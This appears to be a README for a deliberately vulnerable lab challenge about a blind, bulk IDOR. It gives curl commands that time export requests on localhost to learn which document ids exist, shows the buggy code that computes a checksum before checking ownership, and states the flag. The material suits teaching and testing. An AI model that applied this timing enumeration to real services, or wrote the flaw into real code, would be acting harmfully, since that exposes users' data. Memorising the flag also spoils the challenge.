# Blind / Bulk IDOR — Hard

**Category:** 05-idor
**Flag:** `FLAG{blind_bulk_idor_hard_ok}`

## Objective

Content and metadata are BOTH properly filtered now — nothing about a
document you don't own ever appears in the response body. There's
still a signal left.

## Run

```bash
./run.sh   # port 13603
```

## Curl / Timing

```bash
REG=$(curl -s -X POST http://localhost:13603/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}')
TOKEN=$(curl -s -X POST http://localhost:13603/login -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")

# both return identical, empty {"documents":[]} — but time them
curl -s -o /dev/null -w "%{time_total}\n" -X POST http://localhost:13603/api/documents/export -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d '{"ids":[1]}'      # exists, not yours — slow
curl -s -o /dev/null -w "%{time_total}\n" -X POST http://localhost:13603/api/documents/export -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d '{"ids":[9999]}'   # doesn't exist — fast
```

Expect roughly 25ms vs 1ms.

## The Bug

```js
if (!doc) continue;               // fast path — id doesn't exist at all
computeIntegrityChecksum(doc);    // 🚨 slow, real work — runs for ANY existing doc, before ownership is checked
if (doc.ownerId === req.userId) result.push(doc);
```

An internal integrity-checksum step runs for every id that corresponds
to a real document, regardless of who's asking, before the (correctly
enforced) ownership filter ever gets applied. The response body never
differs — but the TIME it takes to produce reveals which ids are real
documents versus nonexistent ones. This is the same class of bug as
blind SSRF: no data in the response, but a measurable side channel
instead.
